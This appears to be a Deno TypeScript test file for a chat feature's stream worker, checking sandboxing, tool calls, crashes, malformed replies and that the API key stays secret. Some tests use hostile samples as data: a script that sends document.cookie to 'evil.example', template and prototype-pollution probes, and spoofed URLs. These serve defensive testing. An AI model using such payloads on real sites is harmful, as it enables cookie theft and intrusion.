/**
 * @module
 * Running the chat's turns on the shell host (streamThread.ts, agent chat step 6, ADR-0536): each
 * turn in a stream worker of its own, fenced to the one host and port of the model asked. The real
 * worker runs below against servers on this computer that play what real models do: stream words,
 * ask for a tool, stall, send a page that is not a model's, stream garbage, send far too much, or are
 * not there; and a stand-in worker plays the thread that crashes or goes silent. Whatever happens,
 * the turn ends with one `ended` report and a code of ours, the key is in no report, the next turn
 * starts a fresh worker, and what a model says is text and never an instruction.
 */
import { assert, assertEquals, assertFalse } from "@std/assert";
import { expectPrototypeUntouched, PROTOTYPE_WORDS } from "#test-kit";
import { WorkerChannel, type WorkerLike } from "@notorious/protocol";
import {
  type RunningThread,
  startThread,
  type TurnCall,
  type TurnHandle,
  type TurnReport,
} from "@notorious/core";
import {
  MAX_STREAM_TURNS,
  piecesOf,
  REPORT_PIECE,
  RunningTurn,
  StreamFetcher,
  streamThread,
} from "../streamThread.ts";
import { threadPermissions } from "@notorious/core";

const KEY = "sk-SECRETKEY-0123456789";

/**
 * One server-sent event of a model's reply that says `content`.
 */
function chunk(content: string, finish: string | null = null): string {
  const choice = { index: 0, delta: { role: "assistant", content }, finish_reason: finish };
  return `data: ${
    JSON.stringify({ id: "x", object: "chat.completion.chunk", choices: [choice] })
  }\n\n`;
}

/**
 * A reply of `words` and the end of the stream.
 */
function reply(...words: string[]): string {
  return `${words.map((word) => chunk(word)).join("")}${chunk("", "stop")}data: [DONE]\n\n`;
}

/**
 * A reply that asks for the tool `name` with `argumentText`, then stops, as local servers send it.
 */
function toolCallReply(name: string, argumentText: string): string {
  const call = {
    id: "call_1",
    index: 0,
    type: "function",
    function: { name, arguments: argumentText },
  };
  const delta = { role: "assistant", content: "", tool_calls: [call] };
  const whole = {
    id: "chatcmpl-1",
    object: "chat.completion.chunk",
    created: 1764720000,
    model: "llama3.2:3b",
    choices: [{ index: 0, delta, finish_reason: null }],
  };
  return `data: ${JSON.stringify(whole)}

${chunk("", "stop")}data: [DONE]

`;
}

/**
 * What a model server on this computer answers: the body for request number n (from 1).
 */
type Script = (number: number, body: string) => Response | Promise<Response>;

/**
 * An event stream response of `body`, in `size` pieces.
 */
function stream(body: string, size = 0): Response {
  const encoder = new TextEncoder();
  const pieces = size === 0
    ? [body]
    : Array.from({ length: Math.ceil(body.length / size) }, (_, i) =>
      body.slice(i * size, (i + 1) * size));
  return new Response(
    new ReadableStream<Uint8Array>({
      start(controller) {
        for (const piece of pieces) controller.enqueue(encoder.encode(piece));
        controller.close();
      },
    }),
    { headers: { "content-type": "text/event-stream" } },
  );
}

/**
 * A response that sends `body` and then waits for ever, as a model that stalls does.
 */
function stalled(body: string, closed: AbortSignal): Response {
  const encoder = new TextEncoder();
  return new Response(
    new ReadableStream<Uint8Array>({
      start(controller) {
        controller.enqueue(encoder.encode(body));
        closed.addEventListener("abort", () => controller.close(), { once: true });
      },
    }),
    { headers: { "content-type": "text/event-stream" } },
  );
}

/**
 * A model server on this computer playing `script`, and what it was asked.
 */
function serve(script: Script) {
  const bodies: string[] = [];
  const headers: Array<Readonly<Record<string, string>>> = [];
  const closed = new AbortController();
  const server = Deno.serve({ hostname: "127.0.0.1", port: 0, onListen() {} }, async (request) => {
    const body = await request.text();
    bodies.push(body);
    headers.push(Object.fromEntries(request.headers.entries()));
    return await script(bodies.length, body);
  });
  const port = server.addr.port;
  return {
    port,
    endpoint: `http://127.0.0.1:${port}/v1`,
    bodies,
    headers,
    closed: closed.signal,
    async close() {
      closed.abort();
      await server.shutdown();
    },
  };
}

/**
 * A turn that asks `text` of the model at `endpoint`.
 */
function turnAt(endpoint: string, patch: Partial<TurnCall> = {}): TurnCall {
  return {
    shape: "openai-compatible",
    endpoint,
    model: "llama3.2:3b",
    key: null,
    messages: [{ role: "user", text: "Move b1." }],
    tools: [],
    ...patch,
  };
}

/**
 * What a turn reported, and how it ended.
 */
interface Heard {
  readonly reports: TurnReport[];
  readonly end: Extract<TurnReport, { kind: "ended" }>;
  readonly words: string;
}

/**
 * Runs a turn to its end, answering each call it asks for with `answer` and stopping it when
 * `stopWhen` says so after a report. Fails the test if no end comes in `limit` milliseconds.
 */
async function run(
  fetcher: StreamFetcher,
  call: TurnCall,
  options: {
    readonly answer?: (name: string) => { ok: boolean; text: string };
    readonly stopWhen?: (report: TurnReport) => boolean;
    readonly limit?: number;
  } = {},
): Promise<Heard> {
  const reports: TurnReport[] = [];
  return await new Promise<Heard>((resolve, reject) => {
    const timer = setTimeout(
      () => reject(new Error("the turn never ended")),
      options.limit ?? 20_000,
    );
    let handle: TurnHandle | null = null;
    handle = fetcher.start(call, (report) => {
      reports.push(report);
      if (report.kind === "tool" && options.answer !== undefined) {
        const answered = options.answer(report.name);
        handle?.answer(report.callId, answered.ok, answered.text);
      }
      if (options.stopWhen?.(report) === true) handle?.stop();
      if (report.kind !== "ended") return;
      clearTimeout(timer);
      const words = reports.flatMap((each) =>
        each.kind === "event" && each.event.type === "text" ? [each.event.text] : []
      ).join("");
      resolve({ reports, end: report, words });
    });
  });
}

/**
 * The fetcher over the real stream worker, which the shell host starts for each turn.
 */
function real(): StreamFetcher {
  return new StreamFetcher(true);
}

/**
 * A stand-in thread: its worker answers every message with `play`, so a test can crash it, leave
 * it silent or make it say what it likes.
 */
function standIn(
  play: (message: Readonly<Record<string, unknown>>, worker: WorkerLike) => void,
): RunningThread {
  const worker: WorkerLike = {
    onmessage: null,
    onerror: null,
    postMessage(message) {
      // What a worker is sent is a plain object; the stand-in reads it as one.
      if (typeof message === "object") {
        queueMicrotask(() => play(Object.fromEntries(Object.entries(message)), worker));
      }
    },
    terminate() {},
  };
  return { specification: streamThread("127.0.0.1:1"), channel: new WorkerChannel(worker) };
}

/**
 * Sends `data` from a stand-in worker to its channel.
 */
function say(worker: WorkerLike, data: Readonly<Record<string, unknown>>): void {
  worker.onmessage?.(new MessageEvent("message", { data }));
}

Deno.test("stream thread: the worker is fenced to the model's one host and port and holds the host name and nothing else", () => {
  const specification = streamThread("127.0.0.1:11434");
  const permissions = threadPermissions(specification, { vault: "", searchIndex: "" });
  assertEquals(permissions.net, ["127.0.0.1:11434"]);
  assertEquals(permissions.sys, ["hostname"]);
  assertEquals(permissions.write, false);
  assertEquals(permissions.env, false);
  assertEquals(permissions.run, false);
  assertEquals(permissions.ffi, false);
  assertEquals(specification.role, "model");
});

Deno.test("stream thread: a turn streams a model's words, ends answered, and the key is in no report", async () => {
  const server = serve(() => stream(reply("Three", " notes."), 40));
  try {
    const heard = await run(real(), turnAt(server.endpoint, { key: KEY }));
    assertEquals(heard.words, "Three notes.");
    assertEquals(heard.end, { kind: "ended", outcome: "answered", code: null });
    assertFalse(JSON.stringify(heard.reports).includes(KEY));
    assertEquals(heard.reports.filter((report) => report.kind === "ended").length, 1);
    // The one request went to the one server, with the key in its header and the history in its body.
    assertEquals(server.bodies.length, 1);
    assertEquals(server.headers[0]?.["authorization"], `Bearer ${KEY}`);
    assert(server.bodies[0]?.includes("Move b1."));
  } finally {
    await server.close();
  }
});

Deno.test("stream thread: a tool call the model asks for goes to the core, its answer goes back, and the model goes on", async () => {
  // The model's first reply is one tool call, then the stop word local servers send with it.
  const call = toolCallReply("board_block_move", '{"id":"b1","x":120}');
  const server = serve((number) => stream(number === 1 ? call : reply("Moved.")));
  try {
    const tools = [{
      name: "board_block_move",
      description: "Moves a block",
      parameters: { type: "object" },
    }];
    const heard = await run(real(), turnAt(server.endpoint, { tools }), {
      answer: () => ({ ok: true, text: "RESULT done" }),
    });
    const asked = heard.reports.find((report) => report.kind === "tool");
    assertEquals(asked?.kind === "tool" ? asked.name : "", "board_block_move");
    assertEquals(asked?.kind === "tool" ? asked.input : null, { id: "b1", x: 120 });
    assertEquals(heard.words, "Moved.");
    assertEquals(heard.end.outcome, "answered");
    assert(server.bodies[1]?.includes("RESULT done"), "the second request carries the result");
  } finally {
    await server.close();
  }
});

Deno.test("stream thread: Stop mid reply ends the turn as stopped at once and lets the stalled request go", async () => {
  const server = serve(() => stalled(chunk("Partly"), new AbortController().signal));
  try {
    const heard = await run(real(), turnAt(server.endpoint), {
      stopWhen: (report) => report.kind === "event",
    });
    assertEquals(heard.end, { kind: "ended", outcome: "stopped", code: null });
    assert(heard.words.startsWith("Partly"));
  } finally {
    await server.close();
  }
});

Deno.test("stream thread: a model that is not there ends the turn as unreachable, and the next turn works", async () => {
  const gone = serve(() => stream(reply("never")));
  const endpoint = gone.endpoint;
  await gone.close();
  const fetcher = real();
  const heard = await run(fetcher, turnAt(endpoint));
  assertEquals(heard.end, { kind: "ended", outcome: "failed", code: "model.unreachable" });
  assertEquals(heard.words, "");
  // Nothing is left running, and a server that is up again answers the next turn.
  await new Promise((resolve) => setTimeout(resolve, 100));
  assertEquals(fetcher.running, 0);
  const back = serve(() => stream(reply("Back.")));
  try {
    const again = await run(fetcher, turnAt(back.endpoint));
    assertEquals(again.words, "Back.");
  } finally {
    await back.close();
  }
});

Deno.test("stream thread: a page that is not a model's, a refusal, garbage and a huge reply each end the turn with a code and no word of the server's", async () => {
  // Each server plays a way of going wrong, with the code the turn must end with.
  const cases: Array<[string, Script, string]> = [
    [
      "a web page",
      () =>
        new Response("<html><script>steal()</script></html>", {
          headers: { "content-type": "text/html" },
        }),
      "model.not-protocol",
    ],
    ["a refusal", () => new Response("SERVERWORDS", { status: 401 }), "model.rejected"],
    [
      "garbage after a first word",
      () =>
        stream(
          chunk("Hel") + 'data: {"id":"x","choices":[{"delta":{"content\n\ndata: not json\n\n',
        ),
      "model.not-protocol",
    ],
    [
      "a huge reply",
      () => stream(reply("x".repeat(9 * 1024 * 1024)), 1024 * 1024),
      "model.too-large",
    ],
  ];
  for (const [name, script, code] of cases) {
    const server = serve(script);
    try {
      const heard = await run(real(), turnAt(server.endpoint), { limit: 60_000 });
      assertEquals(heard.end.outcome, "failed", name);
      assertEquals(heard.end.code, code, name);
      assertFalse(JSON.stringify(heard.reports).includes("steal"), name);
      assertFalse(
        JSON.stringify(heard.reports).includes("SERVERWORDS"),
        `${name}: the server's words`,
      );
    } finally {
      await server.close();
    }
  }
});

Deno.test("stream thread: script-shaped text from a model is words, handed over as they came and never run", async () => {
  const shaped =
    "<script>fetch('http://evil.example/'+document.cookie)</script> {{7*7}} ${process.env} __proto__";
  const server = serve(() => stream(reply(shaped)));
  try {
    const heard = await run(real(), turnAt(server.endpoint));
    assertEquals(heard.words, shaped);
    assertEquals(heard.end.outcome, "answered");
  } finally {
    await server.close();
  }
});

Deno.test("stream thread: an address that is not for this host's fence is refused by name before any thread starts", async () => {
  let started = 0;
  const fetcher = new StreamFetcher(true, () => {
    started += 1;
    return Promise.reject(new Error("never"));
  });
  for (
    const endpoint of [
      "http://example.com/v1",
      "ftp://127.0.0.1/v1",
      "http://user:pass@127.0.0.1/v1",
      "http://127.0.0.1/v1?x=1",
      "http://xn--80ak6aa92e.com/v1",
      "http://127.0.0.1/​v1",
      "not an address",
    ]
  ) {
    const heard = await run(fetcher, turnAt(endpoint));
    assertEquals(heard.end.outcome, "failed", endpoint);
    assertEquals(heard.end.code, "model.address-refused", endpoint);
  }
  assertEquals(started, 0);
});

Deno.test("stream thread: a worker that crashes mid turn ends it as unreachable, and the next turn starts a fresh worker", async () => {
  let starts = 0;
  const fetcher = new StreamFetcher(true, () => {
    starts += 1;
    return Promise.resolve(standIn((message, worker) => {
      if (message["type"] !== "stream.start") return;
      const id = message["id"];
      say(worker, { type: "stream.event", id, event: { type: "text", text: "Half" } });
      // The first worker dies after its first word; the second answers whole.
      if (starts === 1) worker.onerror?.(new ErrorEvent("error", { message: "boom" }));
      else say(worker, { type: "stream.ended", id, outcome: "answered" });
    }));
  });
  const first = await run(fetcher, turnAt("http://127.0.0.1:9/v1"));
  assertEquals(first.words, "Half");
  assertEquals(first.end, { kind: "ended", outcome: "failed", code: "model.unreachable" });
  const second = await run(fetcher, turnAt("http://127.0.0.1:9/v1"));
  assertEquals(second.end, { kind: "ended", outcome: "answered", code: null });
  assertEquals(starts, 2, "each turn has a worker of its own");
});

Deno.test("stream thread: a reply cut at the length limit reaches the core marked truncated, and a mark that is not ours never does (#3920)", async () => {
  // The worker's mark on the end goes through to the core as it was said.
  for (const truncated of ["length", "filtered"] as const) {
    const fetcher = new StreamFetcher(true, () =>
      Promise.resolve(standIn((message, worker) => {
        if (message["type"] !== "stream.start") return;
        say(worker, {
          type: "stream.ended",
          id: message["id"],
          outcome: "answered",
          truncated,
        });
      })));
    const heard = await run(fetcher, turnAt("http://127.0.0.1:9/v1"));
    assertEquals(heard.end, { kind: "ended", outcome: "answered", code: null, truncated });
  }
  // A mark that is not one of ours makes the report unreadable, so the turn ends as failed.
  const hostile = new StreamFetcher(true, () =>
    Promise.resolve(standIn((message, worker) => {
      if (message["type"] !== "stream.start") return;
      say(worker, {
        type: "stream.ended",
        id: message["id"],
        outcome: "answered",
        truncated: "__proto__",
      });
    })), 200);
  const refused = await run(hostile, turnAt("http://127.0.0.1:9/v1"));
  assertEquals(refused.end.outcome, "failed");
});

Deno.test("stream thread: a worker that goes silent is given up on after the quiet limit, and a worker that speaks is not", async () => {
  const silent = new StreamFetcher(true, () => Promise.resolve(standIn(() => {})), 60);
  const heard = await run(silent, turnAt("http://127.0.0.1:9/v1"));
  assertEquals(heard.end, { kind: "ended", outcome: "failed", code: "model.unreachable" });
  // A worker that keeps saying something within the limit is waited on past it.
  const talking = new StreamFetcher(true, () =>
    Promise.resolve(standIn((message, worker) => {
      if (message["type"] !== "stream.start") return;
      const id = message["id"];
      let said = 0;
      const timer = setInterval(() => {
        said += 1;
        if (said < 6) say(worker, { type: "stream.event", id, event: { type: "waiting" } });
        else {
          clearInterval(timer);
          say(worker, { type: "stream.ended", id, outcome: "answered" });
        }
      }, 30);
    })), 100);
  const done = await run(talking, turnAt("http://127.0.0.1:9/v1"));
  assertEquals(done.end.outcome, "answered");
});

Deno.test("stream thread: hostile: a worker's malformed, unknown and oversized messages never reach the core as anything but a failure", async () => {
  const fetcher = new StreamFetcher(true, () =>
    Promise.resolve(standIn((message, worker) => {
      if (message["type"] !== "stream.start") return;
      const id = message["id"];
      say(worker, { type: "stream.event", id, event: { type: "constructor", text: "x" } });
      say(worker, { type: "tool.call", id, callId: "x".repeat(200), name: "n", input: {} });
      say(worker, { type: "stream.ended", id, outcome: "exploded", code: "__proto__" });
      say(worker, { type: "nothing", id });
    })), 200);
  await expectPrototypeUntouched(async () => {
    const heard = await run(fetcher, turnAt("http://127.0.0.1:9/v1"));
    // None of the unreadable reports reached the core; the turn ends when the worker goes quiet.
    assertEquals(heard.reports.filter((report) => report.kind !== "ended"), []);
    assertEquals(heard.end.outcome, "failed");
  });
});

Deno.test("stream thread: a host that has no way to reach a model, and one past its turns, refuse by code and start nothing", async () => {
  let started = 0;
  const start = () => {
    started += 1;
    return Promise.resolve(standIn(() => {}));
  };
  const off = new StreamFetcher(false, start);
  assertEquals((await run(off, turnAt("http://127.0.0.1:9/v1"))).end.code, "model.unreachable");
  const busy = new StreamFetcher(true, start, 5_000);
  const waiting: TurnHandle[] = [];
  for (let index = 0; index < MAX_STREAM_TURNS; index++) {
    waiting.push(busy.start(turnAt("http://127.0.0.1:9/v1"), () => {}));
  }
  await new Promise((resolve) => setTimeout(resolve, 20));
  const refused = await run(busy, turnAt("http://127.0.0.1:9/v1"));
  assertEquals(refused.end.code, "model.request-refused");
  assertEquals(started, MAX_STREAM_TURNS, "no thread for the turn past the limit");
  for (const turn of waiting) turn.stop();
});

Deno.test("stream thread: a model name or an id shaped like a prototype name is text, and starts one worker, not a crash", async () => {
  const server = serve(() => stream(reply("ok")));
  try {
    await expectPrototypeUntouched(async () => {
      for (const word of PROTOTYPE_WORDS.slice(0, 4)) {
        const heard = await run(real(), turnAt(server.endpoint, { model: word }));
        assertEquals(heard.end.outcome, "answered", word);
      }
    });
  } finally {
    await server.close();
  }
});

Deno.test("stream thread: startThread starts the real worker with the stream thread's permissions", async () => {
  const thread = await startThread(streamThread("127.0.0.1:1"), { vault: "", searchIndex: "" });
  try {
    assertEquals(thread.specification.role, "model");
  } finally {
    thread.channel.close();
  }
});

Deno.test("stream thread: a long piece of the model's words, a whole reply from a server that does not stream, goes to the core in pieces that join to the original", async () => {
  // A character of two code units at every cut: no piece splits it.
  const long = "ab𝔘".repeat(20_000);
  const fetcher = new StreamFetcher(true, () =>
    Promise.resolve(standIn((message, worker) => {
      if (message["type"] !== "stream.start") return;
      const id = message["id"];
      say(worker, { type: "stream.event", id, event: { type: "text", text: long } });
      say(worker, { type: "stream.ended", id, outcome: "answered" });
    })));
  const heard = await run(fetcher, turnAt("http://127.0.0.1:9/v1"));
  const pieces = heard.reports.flatMap((report) =>
    report.kind === "event" && report.event.type === "text" ? [report.event.text] : []
  );
  assert(pieces.length > 3);
  assert(pieces.every((piece) => piece.length <= REPORT_PIECE));
  assertEquals(pieces.join(""), long);
  assertEquals(heard.end.outcome, "answered");
  assertEquals(piecesOf(""), []);
  assertEquals(piecesOf("x".repeat(REPORT_PIECE)).length, 1);
  assertEquals(piecesOf("x".repeat(REPORT_PIECE + 1)).length, 2);
});

Deno.test("stream thread: a call the core has not answered holds the quiet limit, so a slow tool or a person deciding is not cut off (review of #3102)", async () => {
  const holder: { handle: TurnHandle | null } = { handle: null };
  const fetcher = new StreamFetcher(
    true,
    () =>
      Promise.resolve(standIn((message, worker) => {
        if (message["type"] === "stream.start") {
          say(worker, {
            type: "tool.call",
            id: message["id"],
            callId: "c1",
            name: "call_tool",
            input: {},
          });
        }
        // The worker is silent while it waits for the core; the result ends the turn.
        if (message["type"] === "tool.result") {
          say(worker, { type: "stream.ended", id: message["id"], outcome: "answered" });
        }
      })),
    60,
  );
  const heard: TurnReport[] = [];
  const done = new Promise<void>((resolve) => {
    holder.handle = fetcher.start(turnAt("http://127.0.0.1:9/v1"), (report) => {
      heard.push(report);
      if (report.kind === "ended") resolve();
    });
  });
  // Several times the quiet limit passes with the call out, and the turn is still running.
  await new Promise((resolve) => setTimeout(resolve, 250));
  assertEquals(heard.map((report) => report.kind), ["tool"]);
  holder.handle?.answer("c1", true, "RESULT done");
  await done;
  assertEquals(heard.at(-1), { kind: "ended", outcome: "answered", code: null });
  // After the answer the limit counts again: a worker that then goes silent is given up on.
  const silent = new StreamFetcher(
    true,
    () =>
      Promise.resolve(standIn((message, worker) => {
        if (message["type"] === "stream.start") {
          say(worker, { type: "tool.call", id: message["id"], callId: "c2", name: "n", input: {} });
        }
      })),
    60,
  );
  const held: { handle: TurnHandle | null } = { handle: null };
  const gaveUp = new Promise<TurnReport>((resolve) => {
    held.handle = silent.start(turnAt("http://127.0.0.1:9/v1"), (report) => {
      if (report.kind === "tool") queueMicrotask(() => held.handle?.answer("c2", true, "x"));
      if (report.kind === "ended") resolve(report);
    });
  });
  assertEquals(await gaveUp, { kind: "ended", outcome: "failed", code: "model.unreachable" });
});

Deno.test("stream thread: a turn that ended before its worker was ready sends nothing and arms no timer (review of #3102)", () => {
  const posted: unknown[] = [];
  const thread = standIn(() => {});
  const turn = new RunningTurn(() => {}, 60);
  turn.end({ kind: "ended", outcome: "failed", code: "model.unreachable" });
  const original = thread.channel.stream.bind(thread.channel);
  thread.channel.stream = (message, listener) => {
    posted.push(message);
    return original(message, listener);
  };
  turn.attach(thread, turnAt("http://127.0.0.1:9/v1"), "http://127.0.0.1:9/v1");
  assertEquals(posted, [], "the key was sent to no worker");
});
